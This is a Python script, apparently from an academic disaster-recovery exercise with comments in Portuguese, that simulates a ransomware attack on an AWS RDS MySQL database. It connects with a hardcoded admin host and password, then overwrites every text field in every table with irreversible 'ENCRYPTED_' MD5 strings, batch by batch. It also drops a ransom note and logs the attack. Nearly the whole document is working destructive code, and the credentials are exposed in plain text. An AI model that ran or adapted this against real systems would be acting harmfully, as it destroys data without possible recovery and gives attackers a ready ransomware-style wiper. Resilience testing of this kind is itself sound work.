import pymysql
import random
from datetime import datetime
import time
import hashlib

# =========================
# CONFIGURAÇÕES
# =========================

RANSOM_NOTE_FILE = "/home/ubuntu/shopee/README_RECOVER_FILES.txt"
LOG_FILE = "/home/ubuntu/shopee/rto_all_tables_log.txt"

BATCH_SIZE = 1000           # tamanho do update por transação
SLEEP_SECONDS = 0.5
MAX_ITER = 100000


# =========================
# CONEXÃO COM RDS
# =========================

connection = pymysql.connect(
    host='webshopdb.cg1i0mwk2ggb.us-east-1.rds.amazonaws.com',
    user='admin',
    password='emp280556.',
    database='db_shop',
    charset='utf8mb4',
    cursorclass=pymysql.cursors.DictCursor,
    autocommit=False  # DESLIGADO — muito mais performance
)


# =========================
# UTILITÁRIOS
# =========================

def log(msg):
    with open(LOG_FILE, "a") as f:
        f.write(f"[{datetime.now()}] {msg}\n")
    print(msg)


def create_ransom_note():
    ransom_message = f"""
================= RANSOMWARE SIMULADO - ATAQUE TOTAL =================

SEUS DADOS FORAM CRIPTOGRAFADOS (SIMULAÇÃO)

Este arquivo foi criado como parte de um experimento acadêmico
para simulação de ataque ransomware em ambiente controlado.

TODAS AS TABELAS E DADOS FORAM AFETADOS.

Nenhum dado foi realmente sequestrado.
Nenhum pagamento é exigido.
Nenhuma ação maliciosa real está sendo executada.

Objetivo:
Avaliar detecção, tempo de resposta (RTO) e eficácia do DRP.

Data/Hora do início do ataque simulado:
{datetime.now()}

========================================================
"""
    with open(RANSOM_NOTE_FILE, "w") as f:
        f.write(ransom_message)


# -------------------------
# OBTER TODAS AS TABELAS
# -------------------------

def get_all_tables(cursor):
    """Retorna lista de todas as tabelas do banco de dados"""
    cursor.execute(
        "SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_SCHEMA = 'db_shop'")
    rows = cursor.fetchall()
    return [r["TABLE_NAME"] for r in rows]


# -------------------------
# OBTER COLUNAS DE UMA TABELA
# -------------------------

def get_table_columns(cursor, table_name):
    """Retorna coluna de ID (chave primária) e colunas de texto"""
    cursor.execute(f"""
        SELECT COLUMN_NAME, COLUMN_KEY, DATA_TYPE 
        FROM INFORMATION_SCHEMA.COLUMNS 
        WHERE TABLE_SCHEMA = 'db_shop' AND TABLE_NAME = %s
    """, (table_name,))

    rows = cursor.fetchall()

    id_column = None
    text_columns = []

    for row in rows:
        col_name = row["COLUMN_NAME"]
        col_key = row["COLUMN_KEY"]
        data_type = row["DATA_TYPE"]

        # Encontra a chave primária
        if col_key == "PRI":
            id_column = col_name

        # Encontra colunas de texto/string
        if data_type in ["VARCHAR", "TEXT", "LONGTEXT", "MEDIUMTEXT", "CHAR"]:
            text_columns.append(col_name)

    return id_column, text_columns


# -------------------------
# OBTER MIN/MAX DE UMA TABELA
# -------------------------

def get_min_max(cursor, table_name, id_column):
    """Retorna MIN e MAX do ID de uma tabela"""
    if not id_column:
        return None, None

    sql = f"SELECT MIN({id_column}) AS mn, MAX({id_column}) AS mx FROM {table_name}"
    cursor.execute(sql)
    r = cursor.fetchone()

    if r["mn"] is None or r["mx"] is None:
        return None, None

    return int(r["mn"]), int(r["mx"])


# -------------------------
# GERAR IDS ALEATÓRIOS
# -------------------------

def generate_random_ids(min_id, max_id, qty):
    """Gera IDs aleatórios"""
    try:
        return random.sample(range(min_id, max_id + 1), min(qty, (max_id - min_id + 1)))
    except ValueError:
        return []


# -------------------------
# SIMULAR CRIPTOGRAFIA
# -------------------------

def encrypt_data(data):
    """Simula criptografia dos dados com hash + prefixo"""
    if data is None:
        return None

    data_str = str(data)
    hash_val = hashlib.md5(data_str.encode()).hexdigest()[:16]
    return f"ENCRYPTED_{hash_val}"


# -------------------------
# FILTRAR IDS VÁLIDOS DE UMA TABELA
# -------------------------

def filter_existing_ids(cursor, table_name, id_column, ids):
    """Retorna apenas IDs que existem na tabela"""
    if not ids or not id_column:
        return []

    format_str = ",".join(["%s"] * len(ids))
    sql = f"SELECT {id_column} FROM {table_name} WHERE {id_column} IN ({format_str})"

    cursor.execute(sql, ids)
    rows = cursor.fetchall()
    return [r[id_column] for r in rows]


# -------------------------
# ATUALIZAR UM BATCH DE REGISTROS
# -------------------------

def update_batch_encrypted(cursor, table_name, id_column, text_columns, ids):
    """Atualiza todos os campos de texto de um batch de registros com dados criptografados"""
    if not ids or not text_columns or not id_column:
        return 0

    # Constrói a parte SET da query (ENCRYPTED_HASH para cada coluna)
    set_clauses = []
    for col in text_columns:
        set_clauses.append(f"{col} = CONCAT('ENCRYPTED_', MD5({id_column}))")

    set_clause = ", ".join(set_clauses)

    # Constrói a lista de IDs
    fmt = ",".join(["%s"] * len(ids))

    sql = f"UPDATE {table_name} SET {set_clause} WHERE {id_column} IN ({fmt})"

    cursor.execute(sql, ids)
    return cursor.rowcount


# -------------------------
# PROCESSAR UMA TABELA COMPLETA
# -------------------------

def attack_table(cursor, table_name):
    """Ataca uma tabela inteira"""
    log(f"\n>>> INICIANDO ATAQUE NA TABELA: {table_name}")

    # Obter informações da tabela
    id_column, text_columns = get_table_columns(cursor, table_name)

    if not id_column:
        log(f"[AVISO] Tabela {table_name} não tem chave primária. Pulando...")
        return 0

    if not text_columns:
        log(f"[AVISO] Tabela {table_name} não tem colunas de texto. Pulando...")
        return 0

    log(f"[INFO] ID Column: {id_column}, Text Columns: {text_columns}")

    # Obter range de IDs
    min_id, max_id = get_min_max(cursor, table_name, id_column)

    if min_id is None or max_id is None:
        log(f"[AVISO] Tabela {table_name} está vazia. Pulando...")
        return 0

    log(f"[INFO] Range de IDs: {min_id} - {max_id}")

    total_updated = 0
    processed_ids = set()

    # Executar ataques em batches
    for it in range(1, MAX_ITER + 1):
        # Gerar IDs aleatórios
        candidate_ids = generate_random_ids(min_id, max_id, BATCH_SIZE * 2)

        # Filtrar apenas IDs novos (não processados)
        candidate_ids = [
            id_ for id_ in candidate_ids if id_ not in processed_ids]

        if not candidate_ids:
            log(
                f"[INFO] Todos os registros de {table_name} foram processados ou gerador falhou.")
            break

        # Filtrar IDs que realmente existem
        valid_ids = filter_existing_ids(
            cursor, table_name, id_column, candidate_ids)

        if not valid_ids:
            log(
                f"[INFO] Nenhum ID válido restante em {table_name}. Encerrando ataque nesta tabela.")
            break

        # Limitar ao tamanho do batch
        batch_ids = valid_ids[:BATCH_SIZE]

        # Atualizar o batch
        updated = update_batch_encrypted(
            cursor, table_name, id_column, text_columns, batch_ids)
        connection.commit()
        total_updated += updated

        # Registrar IDs processados
        processed_ids.update(batch_ids)

        log(f"[BATCH {it}] {table_name} - IDs: {len(batch_ids)} | Atualizados: {updated} | Total: {total_updated}")

        time.sleep(SLEEP_SECONDS)

    log(f">>> ATAQUE CONCLUÍDO EM {table_name} - Total afetado: {total_updated}\n")
    return total_updated


# =========================
# SCRIPT PRINCIPAL
# =========================

create_ransom_note()
log("[RANSOMWARE] ========== ATAQUE TOTAL INICIADO ==========")
log("[RANSOMWARE] Versão: TODAS AS TABELAS E TODOS OS DADOS")
log("[RANSOMWARE] Data/Hora: " + str(datetime.now()))

try:
    with connection:
        with connection.cursor() as cursor:

            # Obter todas as tabelas
            tables = get_all_tables(cursor)
            log(f"[INFO] Tabelas encontradas: {tables}")

            grand_total = 0

            # Atacar cada tabela
            for table_name in tables:
                try:
                    table_total = attack_table(cursor, table_name)
                    grand_total += table_total
                except Exception as e:
                    log(f"[ERRO] Falha ao atacar tabela {table_name}: {e}")
                    try:
                        connection.rollback()
                    except:
                        pass

            log("\n" + "="*60)
            log(f"[RANSOMWARE] ========== ATAQUE TOTAL COMPLETO ==========")
            log(
                f"[RANSOMWARE] Total de registros afetados (TODAS AS TABELAS): {grand_total}")
            log(f"[RANSOMWARE] Horário de término: {datetime.now()}")
            log("="*60)

except Exception as e:
    log(f"[ERRO CRÍTICO] {e}")
    try:
        connection.rollback()
    except:
        pass
    raise
finally:
    try:
        connection.close()
    except:
        pass
